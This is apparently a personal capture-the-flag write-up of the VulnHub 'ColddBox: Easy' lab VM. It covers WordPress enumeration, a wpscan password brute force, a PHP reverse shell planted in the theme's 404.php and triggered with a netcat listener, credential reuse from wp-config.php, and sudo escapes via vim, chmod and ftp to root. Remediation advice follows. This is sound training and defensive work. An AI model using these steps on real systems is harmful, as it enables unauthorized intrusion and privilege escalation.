# ColddBox

| Field | Value |
|-------|-------|
| **Source** | VulnHub |
| **OS** | Linux |
| **Difficulty** | Easy |
| **Date Solved** | 2026-12-06 |
| **Techniques** | Enumeration, Brute Force, Reverse Shell, Credential Reuse, Privilege Escalation |
| **Tools** | nmap, gobuster, netcat, wpscan |


## Summary

ColddBox is an *Easy*-rated Linux machine from VulnHub, run here as a local VirtualBox VM. It hosts a WordPress blog on Apache, with SSH relocated to a non-standard high port. The full compromise chain was:

1. Enumerate the network and the box, identify WordPress, and map its structure with gobuster.
2. Fingerprint and enumerate the WordPress install with wpscan, then brute-force the login with rockyou to recover the administrator credentials (`c0ldd : 9876543210`).
3. Turn admin access into remote code execution by editing the active theme's 404.php and planting a PHP reverse shell, landing a shell as www-data.
4. Loot the WordPress database password from wp-config.php and reuse it to become the c0ldd system user.
5. Abuse c0ldd's root sudo rights on vim, chmod and ftp to spawn a root shell.

## Target & scope

- **Platform / source:** VulnHub — ColddBox: Easy (local VirtualBox VM)
- **Target:** 192.168.68.111 (confirmed by MAC `08:00:27:1B:6D:16`, a VirtualBox NIC)
- **Exposed services:** HTTP on 80, SSH on 4512
- **Authorization:** self-hosted lab VM on my own network — no external authorization required

## Enumeration

### Network & port scanning

A host-discovery + service scan across the subnet to find the box, then a full-port scan once I had its IP:

```bash
# locate the box on the LAN
sudo nmap -sS -sV 192.168.68.1/24
# -> target identified at 192.168.68.111 (MAC 08:00:27:1B:6D:16 -> VirtualBox)

# full TCP port + service/version scan of the box
sudo nmap -sS -sV -p- 192.168.68.111
```

Two services were open:

| Port | Service | Version |
| --- | --- | --- |
| 80/tcp | http | Apache httpd 2.4.18 (Ubuntu) |
| 4512/tcp | ssh | OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (protocol 2.0) |

That left two candidate attack vectors — the **web application on port 80** and **SSH on port 4512** (moved off the default 22, but still reachable). With no credentials for SSH, the web app was the natural starting point.

### Web application

```bash
xdg-open http://192.168.68.111
```

Initial observations:

- a login page,
- the site is built on WordPress,
- a search bar is present.

Content discovery with gobuster confirmed a standard WordPress layout plus one custom directory:

```javascript
wp-content     (Status: 301)
wp-admin       (Status: 301)
wp-includes    (Status: 301)
hidden         (Status: 301)
server-status  (Status: 403)
```

The exposed wp-admin pointed straight at WordPress-specific enumeration, so the next move was wpscan — to fingerprint the install and hunt for credentials.

### WordPress enumeration with wpscan

Theme / version fingerprint:

```bash
wpscan --url http://192.168.68.111 --no-update --api-token <TOKEN>
```

- Active theme: **twentyfourteen**, served from `/wp-content/themes/twentyfourteen/`
- Style-URL fingerprint: `style.css?ver=4.1.31`

User enumeration:

```bash
wpscan --url http://192.168.68.111 -e u --no-update --api-token <TOKEN>
```

- Display name: *"the cold in person"* (passive detection)
- Usernames: **c0ldd**, **hugo**, **philip** (author-ID brute forcing)

All three usernames were confirmed valid, so I put them in a `user.txt` file (one per line) and brute-forced their passwords with rockyou. wpscan tests every user in parallel — effectively doing hydra's job against the WordPress login form:

```bash
# user.txt = c0ldd / hugo / philip, one per line
wpscan --url http://192.168.68.111 -U user.txt -P /usr/share/wordlists/rockyou.txt --no-update --api-token <TOKEN>
```

**Result:** `c0ldd : 9876543210` — and c0ldd is an administrator of the site.

### Known vulnerability surface for this WordPress branch

The `?ver=4.1.31` fingerprint places this install in an old WordPress branch with several well-known classes of vulnerability. Only one was needed here, but they are worth recording as the surface that was available:

- **Cross-Site Scripting (XSS):** stored and reflected flaws in comments, post slugs, embeds, media/theme uploads, and editor/admin components.
- **SQL Injection (SQLi):** query flaws in components such as WP\_Query, WP\_Meta\_Query, WP\_Date\_Query, the Link API, and Media Library queries.
- **Path & directory traversal:** file- and translation-handling flaws that can expose or manipulate files outside intended directories.
- **Code execution & deserialization:** PHP file uploads, arbitrary shortcode execution, object injection / deserialization, and remote code execution paths.
- **Access control, CSRF & SSRF:** broken access controls, CSRF, open redirects, information disclosure, and blind SSRF.

The path I actually exploited falls under **code execution** — specifically, authenticated code execution through the theme editor.

## Findings

1. **Weak administrator credentials (WordPress).** The admin account `c0ldd` uses a short numeric password (`9876543210`) that falls to a rockyou dictionary attack, and the login form has no rate-limiting or lockout, so unlimited guessing is possible.
2. **Authenticated remote code execution via the theme editor.** A WordPress administrator can edit theme PHP directly (Appearance → Theme Editor). The media uploader rejects `.php` / `.phtml`, closing the upload route, but 404.php is editable in place — so admin access converts straight into server-side code execution. See Concept: Shells (Bind, Reverse & Listeners) for the reverse-shell mechanics.
3. **Plaintext database credentials reused as a system password.** wp-config.php stores the MySQL password in cleartext, and that exact password also works for the c0ldd Linux account — a credential-reuse failure that bridges the web tier to a shell user.
4. **Over-permissive sudo rights.** c0ldd may run vim, chmod and ftp as root. Each of the three is a well-documented [GTFOBins](https://gtfobins.github.io/) primitive that yields a full root shell.

## Exploitation

Foothold = authenticated WordPress admin → PHP code execution → reverse shell as www-data.

The WordPress media uploader rejected both `.php` and `.phtml`, so a direct malicious upload wasn't available. Instead I used the **theme editor** (Appearance → Theme Editor), which lets an administrator edit the active theme's PHP. I replaced the twentyfourteen theme's **404.php** with the [pentestmonkey PHP reverse shell](https://github.com/pentestmonkey/php-reverse-shell), changing its IP and port to point back at my listener, and saved it.

With the payload in place, I started a netcat listener and then forced WordPress to render a 404 page by requesting a post that doesn't exist — which executes the modified 404.php and fires the shell:

```bash
# listener
nc -lnvp 1234

# trigger a 404 so the modified template executes
curl -v http://192.168.68.111/?p=777
```

The listener caught a reverse shell running as **www-data**.

## Proof / flags

```bash
whoami
# www-data   (initial foothold)
```

Root was obtained after privilege escalation (next section). *\[Add screenshots: the www-data shell, `id` as c0ldd, and the final `id` / flag as root.\]*

## Privilege escalation

Path: **www-data → c0ldd → root.**

The www-data shell had no usable sudo access, and `sudo -l` refused to run because there was no interactive terminal ("no tty present" / "sudo must be run from a terminal"). I upgraded to a semi-interactive TTY with Python's pty module:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### Looting credentials

The site clearly used a database, so the WordPress config was the obvious place to look for reusable secrets. I found `wp-config.php` in the web root:

```bash
cat /var/www/html/wp-config.php
```

```php
/** MySQL database username */
define('DB_USER', 'c0ldd');

/** MySQL database password */
define('DB_PASSWORD', 'cybersecurity');
```

### Credential reuse → c0ldd

The database password had been reused as c0ldd's system password, so I switched to that user:

```bash
su c0ldd        # password: cybersecurity
```

### c0ldd's sudo rights → root

Checking c0ldd's sudo privileges (the output is in Spanish — just the box's locale) revealed three root-runnable binaries:

```bash
sudo -l
#   (root) /usr/bin/vim
#   (root) /bin/chmod
#   (root) /usr/bin/ftp
```

Each is a classic [GTFOBins](https://gtfobins.github.io/) privilege-escalation primitive, and any one of them gives a root shell:

**1. ftp — shell escape.** Launch ftp as root and break out to a shell from its prompt:

```bash
sudo /usr/bin/ftp
# at the ftp> prompt:
!/bin/bash
```

**2. chmod — set SUID on bash.** If chmod runs as root without restriction, flip the SUID bit on /bin/bash so it executes with the owner's (root's) privileges, then launch it with `-p` so bash keeps those elevated privileges instead of dropping them:

```bash
sudo /bin/chmod +s /bin/bash
/bin/bash -p
```

**3. vim — shell escape.** Have the root-run editor spawn a shell directly:

```bash
sudo /usr/bin/vim -c ':!/bin/bash'
```

Any of the three lands a root shell, completing the box.

## Remediation

- **Weak admin password, no login throttling — High.** Enforce a strong password policy, require MFA for admin logins, and rate-limit / lock out repeated failed attempts (e.g. a login-limiter plugin or a WAF rule). A ten-digit numeric password that sits in rockyou offers effectively no protection.
- **Authenticated theme-editor RCE — High.** Disable in-dashboard file editing by setting `DISALLOW_FILE_EDIT` to true in wp-config, keep core/themes/plugins patched, and apply least-privilege roles so day-to-day accounts aren't administrators. Fronting the site with a WAF adds defence in depth.
- **Database password reused as the OS account password — High.** Use a unique credential per service; never let the WordPress DB password double as a system login. Restrict `wp-config.php` file permissions so the web user can read it but it isn't broadly accessible, and rotate the password.
- **Over-permissive sudo on vim / chmod / ftp — Critical.** Remove these entries from sudoers. None of vim, chmod or ftp can be granted passwordless root safely — each trivially escapes to a shell or rewrites system state. If elevation is genuinely needed, scope it to specific, non-interactive commands that cannot spawn a shell.
- **SSH exposed on port 4512 — Low / Informational.** Moving SSH off 22 is obscurity, not security. Enforce key-only authentication, disable root login, and consider restricting access by source where practical.

## Lessons & what I looked up

- **Reliance this box:** Hint used. I solved it live, and at each step I didn't already know, I researched that specific technique (not a ColddBox walkthrough) and logged every source honestly.
- **What I had to look up:** wpscan syntax ([Hackingarticles](https://www.hackingarticles.in/)); the WordPress theme-editor → RCE path ([HackTricks](https://book.hacktricks.wiki/)); the [pentestmonkey php-reverse-shell](https://github.com/pentestmonkey/php-reverse-shell); and the [GTFOBins](https://gtfobins.github.io/) escapes for vim / chmod / ftp.
- **Gap to close next:** recall the sudo/[GTFOBins](https://gtfobins.github.io/) privesc routes and the theme-editor RCE from memory, and run the initial-access chain with no technique guide open — aim for Notes only or Unaided next time.

---

Related playbooks: Playbook: Web App Pentest — Full Kill Chain (RecruitX) · Playbook: Network Service Exploitation (Foothold → Privesc)
